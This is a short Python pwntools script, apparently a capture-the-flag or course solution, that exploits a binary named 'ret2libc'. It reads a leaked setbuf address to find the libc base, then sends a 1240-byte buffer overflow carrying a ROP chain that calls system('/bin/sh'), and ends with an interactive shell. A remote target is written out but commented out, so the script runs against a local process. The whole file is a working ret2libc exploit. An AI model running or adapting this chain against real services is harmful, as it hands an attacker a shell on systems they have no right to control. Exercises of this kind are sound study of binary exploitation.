from pwn import *

host = "6447.lol"
port = "7002"
local = "./ret2libc"

# p = remote(host, port)
p = process(local)

libc_file = "/lib/x86_64-linux-gnu/libc.so.6"
remote_libc = "libc6_2.39-0ubuntu8.6_amd64.so"

libc = ELF(libc_file)
rop = ROP(libc_file)

p.recvuntil(b"- ")
setbuf_addr = int(p.recvline().strip().split(b' ')[0], 16)
libc.address = setbuf_addr - libc.symbols['setbuf']


payload = b'A' * 1240
pop_rdi = libc.address + rop.find_gadget(["pop rdi", "ret"]).address
print(hex(pop_rdi))

payload += p64(pop_rdi)
payload += p64(next(libc.search(b"/bin/sh")))
payload += p64(libc.address + rop.find_gadget(["ret"]).address)
payload += p64(libc.symbols["system"])
# payload = cyclic(10000)
# pause()

p.sendline(payload)

p.interactive()